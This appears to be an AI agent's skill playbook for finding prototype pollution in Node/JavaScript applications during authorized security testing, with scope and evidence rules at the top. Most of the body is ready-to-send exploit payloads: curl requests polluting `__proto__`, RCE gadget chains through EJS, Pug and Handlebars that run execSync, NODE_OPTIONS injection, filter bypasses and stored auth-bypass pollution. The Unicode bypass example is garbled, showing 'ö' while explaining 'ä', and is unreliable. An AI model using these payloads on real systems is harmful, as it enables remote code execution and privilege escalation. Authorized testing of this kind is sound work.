---
name: hunt-prototype-pollution
description: "Invoke this skill when the stack is JavaScript/Node and user input is merged into objects: server-side pollution through query parsers, JSON merge and `__proto__`/`constructor` paths, and client-side pollution that needs a gadget to matter. Covers detection payloads and gadget chains."
---

# Prototype Pollution Hunting

## Runtime contract in this repo

**Scope.** Only assets inside the authorized task scope. The platform blocks `.gov`, `.gov.cn`, `.edu` and `.edu.cn` by default and applies per-task allow and block rules; a new hostname is not a new authorization. If reaching this class would take you outside the task scope, stop and ask rather than widening it.

**Traffic.** Send every request through the recording proxy so the raw request and response are retained as evidence. Out-of-band (interactsh/OAST) egress is **off by default** in this image — the public `interact.sh` is a third party and leaks the host. Where a step below needs a callback, say so and ask the operator for a collaborator they host; do not assume one exists.

**Write-back.** A hit from this playbook is a **lead, not a finding**. Record leads with `record_fact`, marking them `observed` or `inferred`; only a reproduced defect goes to `report_finding`, bound to real captured traffic with `bind_finding_traffic` and quotes copied verbatim. The `finding-evidence` skill is the authority on that contract; never invent traffic ids, quotes or proof.

**Confirmation standard for this class.** A polluted property that changes server behaviour in a request carrying no payload. Client-side pollution alone needs a gadget before it counts.

Cross-references to `hunt-*` names that exist under this repo's `skills/` are loadable skills. Bare topic names are reading pointers from the upstream pack that is not shipped here — they are not skills you can load.


Hunt for prototype pollution vulnerabilities where user-supplied properties merge into `Object.prototype`, affecting all objects in the runtime. Client-side pollution enables DOM XSS, cookie manipulation, and auth bypass. Server-side pollution chains to RCE via gadget chains in template engines (EJS, Pug, Handlebars) and CLI wrappers (child_process, NODE_OPTIONS).

## When to Use

- Application uses JavaScript/Node.js with object merge, clone, or extend operations on user input.
- jQuery `$.extend(true, ...)` or `$.fn.merge()` with deep copy on untrusted data.
- Lodash `_.merge()`, `_.defaultsDeep()`, `_.set()` receiving request body/query params.
- Template engines (EJS, Pug, Handlebars) in the same runtime as user-controlled objects.
- Server-side Node.js with `child_process.exec`/`spawn` accessible via polluted options.

## Quick Detection

```bash
# client-side: pollute via query param
curl --max-time 30 --connect-timeout 10 -sk "https://target.com/page?__proto__[polluted]=true"

# server-side: pollute via JSON body
curl --max-time 30 --connect-timeout 10 -sk -X POST "https://target.com/api/config" \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"isAdmin":true}}'
```

## Procedure

### Phase 1 — Client-Side Pollution Vectors

```bash
# URL query string
https://target.com/?__proto__[test]=polluted
https://target.com/?constructor[prototype][test]=polluted

# JSON body in API
curl --max-time 30 --connect-timeout 10 -sk -X POST "https://target.com/api/data" \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"polluted":"yes"}}'

# Form-encoded
curl --max-time 30 --connect-timeout 10 -sk -X POST "https://target.com/form" \
  -d '__proto__[polluted]=true'

# Via Object.assign / spread in request handlers
curl --max-time 30 --connect-timeout 10 -sk -X PATCH "https://target.com/api/settings" \
  -H "Content-Type: application/json" \
  -d '{"constructor":{"prototype":{"isAdmin":true}}}'
```

### Phase 2 — Server-Side RCE via Gadget Chains

**EJS RCE (outputFunctionName):**
```bash
curl --max-time 30 --connect-timeout 10 -sk -X POST "https://target.com/api/render" \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"outputFunctionName":"_tmp;global.process.mainModule.require(\"child_process\").execSync(\"id\");"}}'
```

**Pug RCE (self.block):**
```bash
curl --max-time 30 --connect-timeout 10 -sk -X POST "https://target.com/api/preferences" \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"block":{"type":"Text","line":"process.mainModule.require(\"child_process\").execSync(\"id\")"}}}'
```

**Handlebars RCE (compileFunction):**
```bash
curl --max-time 30 --connect-timeout 10 -sk -X PUT "https://target.com/api/profile" \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"precompileOptions":{"knownHelpersOnly":false,"compat":true},"compileFunction":"return process.mainModule.require(\"child_process\").execSync(\"id\").toString();"}}'
```

**NODE_OPTIONS injection:**
```bash
curl --max-time 30 --connect-timeout 10 -sk -X POST "https://target.com/api/task" \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"NODE_OPTIONS":"--require /proc/self/environ","shell":"/bin/sh","env":{"NODE_DEBUG":"test"}}}'
```

### Phase 3 — Filter Bypass Techniques

```bash
# Unicode normalization (e.g., ä → a)
https://target.com/?__proto__[test]=1         # blocked
https://target.com/?__pröto__[test]=1         # bypass (ä normalizes to a)

# constructor.prototype path
curl --max-time 30 --connect-timeout 10 -sk -X POST "https://target.com/api/data" \
  -d '{"constructor":{"prototype":{"polluted":true}}}'

# Array pollution (lodash specific)
curl --max-time 30 --connect-timeout 10 -sk -X POST "https://target.com/api/data" \
  -d '{"__proto__":{"polluted":[]}}'  # forces array coercion

# ppfuzz — automated prototype pollution scanner
ppfuzz -u https://target.com/api/merge -m POST -H "Content-Type: application/json"
```

### Phase 4 — Client-Side Exploitation

```javascript
// Verify pollution in browser console
Object.prototype.polluted  // should return the injected value

// DOM XSS via polluted options
// If the app uses jQuery $.extend with polluted {url: "javascript:alert(1)"}

// Auth bypass: pollute isAdmin
// If the app checks if (user.isAdmin) without hasOwnProperty
```

### Phase 5 — Second-Order Pollution

```bash
# Store pollution in database, triggered by background job
curl --max-time 30 --connect-timeout 10 -sk -X POST "https://target.com/api/profile" \
  -H "Content-Type: application/json" \
  -d '{"name":{"__proto__":{"isAdmin":true}}}'

# Later, when an admin views the profile or a cron job processes it,
# the pollution triggers in that context
```

## Pitfalls

- **Not every `__proto__` in a request is a finding.** Only report when the polluted property actually affects application behavior.
- **Node.js 12+ and newer lodash versions have partial mitigations.** Test with older versions first.
- **Server-side pollution requires a gadget.** Polluting random objects without reaching a sink (exec, eval, template) has no impact.
- **BlackFan's client-side prototype pollution catalog** is the canonical reference — cross-check findings against it.

## Verification

1. Inject `__proto__[test]=value` and verify `Object.prototype.test === value` in browser console or server response.
2. For RCE: confirm command execution produces output (id/whoami) in a visible sink.
3. For XSS: verify the polluted property reaches `innerHTML`, `eval`, `document.write`, or a script `src` attribute.
4. Document the exact merge/copy function and the polluted property chain.

## Related Skills

- **Node.js** — Node.js-specific vulnerabilities including prototype pollution in Express/Next.js.
- **cross-site scripting** — DOM XSS often exploitable through client-side prototype pollution.
- **API misconfiguration** — Object merge on request bodies without `hasOwnProperty` checks.

---

## Provenance

Ported into this repo on 2026-12-10 from `azrielnan/artex-ko-main` `skills/hunt-prototype-pollution/SKILL.md` at commit
`cee8a909fad7` (repository licence AGPL-3.0; this playbook's own front matter declared
`MIT`, report count
`n/a`, sources `n/a`). English text and
inline report citations preserved; front matter, cross-references and the runtime contract above were
adapted to this repo's conventions.